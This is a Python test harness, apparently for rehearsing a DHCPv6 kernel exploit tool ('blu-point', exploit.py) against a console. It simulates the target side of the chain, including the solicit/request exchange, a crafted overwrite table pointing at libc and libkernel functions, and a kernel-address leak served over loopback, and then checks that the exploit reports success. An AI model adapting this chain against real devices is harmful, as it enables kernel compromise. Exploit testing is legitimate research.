import os
import socket
import struct
import subprocess
import sys
import threading
import time

KERNEL = 0xFFFFFFFF90000000
LIBC = 0x801000000
LIBKERNEL = 0x802000000
CLOSE = 0x440
TXID = b"\x01\x02\x03"
LEAK = 0x1EF


def swap(value):
    return struct.unpack(">I", struct.pack("<I", value))[0]


class Console(threading.Thread):
    def __init__(self, tool, firmware, address, scope):
        super().__init__(daemon=True)
        sys.path.insert(0, os.path.join(tool, "blu-point"))
        import exploit
        import poc
        import rop

        exploit._load_exploit_offsets(firmware)
        self.poc = poc
        self.fw = poc.FIRMWARE_OFFSETS[firmware]
        self.memset = exploit.MEMSET_IN_LC
        self.returns = rop.KERNEL_OFFSETS[firmware]["rtmsg2_ret"]
        self.scope = scope
        self.sock = socket.socket(socket.AF_INET6, socket.SOCK_DGRAM)
        self.sock.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_MULTICAST_IF, scope)
        self.sock.setsockopt(socket.IPPROTO_IPV6, socket.IPV6_MULTICAST_LOOP, 1)
        self.sock.bind((address, poc.DHCP6_CLIENT_PORT, 0, scope))
        self.steps = []
        self.over = False

    def say(self, kind, options):
        self.sock.sendto(self.poc.dhcp6_msg(kind, TXID, options), ("ff02::1:2", self.poc.DHCP6_SERVER_PORT, 0, self.scope))

    def until(self, wanted, kind, options):
        self.sock.settimeout(1)
        while not self.over:
            self.say(kind, options)
            try:
                data = self.sock.recv(65536)
            except OSError:
                continue
            if data[0] == wanted:
                return data
        raise SystemExit

    def run(self):
        poc, fw = self.poc, self.fw
        base = (fw["n_range"][0] + fw["n_align"] - 1) // fw["n_align"] * fw["n_align"]
        first, second = base + fw["pool_start"], base + fw["buf_hdr"]
        who = poc.dhcp6_option(poc.OPT_CLIENTID, bytes(range(10)))
        self.until(poc.DHCP6_ADVERTISE, poc.DHCP6_SOLICIT, who + poc.dhcp6_option(poc.OPT_IA_NA, bytes(12)))
        self.steps.append("advertise")
        lease = bytes(12) + struct.pack("<I", first & 0xFFFFFFFF) + struct.pack(">II", swap(first >> 32), swap(second & 0xFFFFFFFF))
        self.until(poc.DHCP6_REPLY, poc.DHCP6_REQUEST, who + poc.dhcp6_option(poc.OPT_IA_NA, bytes(12) + poc.dhcp6_option(poc.OPT_IA_ADDR, lease)))
        self.steps.append("reply")
        table = bytes(6) + struct.pack("<QQ", LIBC + self.memset, LIBKERNEL + CLOSE)
        self.sock.settimeout(20)
        self.say(poc.DHCP6_REQUEST, who + poc.dhcp6_option(poc.OPT_SERVERID, table))
        self.sock.recv(65536)
        self.steps.append("overwrite")
        time.sleep(3)
        with socket.create_server(("127.0.0.1", 9020)) as server:
            link = server.accept()[0]
        with link:
            link.settimeout(20)
            link.recv(65536)
            size = 0x98 + 0x58 + 0x20
            leak = bytearray(LEAK)
            struct.pack_into("<H", leak, 0, size)
            struct.pack_into("<Q", leak, size - 0x98 - 0x58 + 0xA8, KERNEL + self.returns)
            link.sendall(leak)
            self.steps.append("leak")
            link.recv(65536)
            link.sendall(struct.pack("<II", 0x11111111, 0x22222222))
            self.steps.append("echo")
            time.sleep(1)


def rehearse(tool, python, firmware, iface, address, scope):
    console = Console(tool, firmware, address, scope)
    command = [
        python, "-X", "utf8", "-B", "-u", os.path.join(tool, "blu-point", "exploit.py"), "--iface", iface, "--target-ip", "127.0.0.1", "--firmware", firmware,
        "--payload", "relapse", "--s2-wait", "30", "--skip-stage1-reply", "--fire-on-request", "--ra-dest", address, "--ra-dest-mac", "02:00:00:00:00:10",
    ]
    running = subprocess.Popen(command, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, env=dict(os.environ, BLUPOINT_S2LOG=os.devnull), encoding="utf-8", errors="replace")
    guard = threading.Timer(100, running.kill)
    guard.start()
    console.start()
    text = running.stdout.read()
    running.wait()
    guard.cancel()
    console.over = True
    console.sock.close()
    done = console.steps == ["advertise", "reply", "overwrite", "leak", "echo"]
    return done and "kernel_base = 0x%x" % KERNEL in text and "Echo: 0x11111111 0x22222222" in text and "DEAD" not in text, text
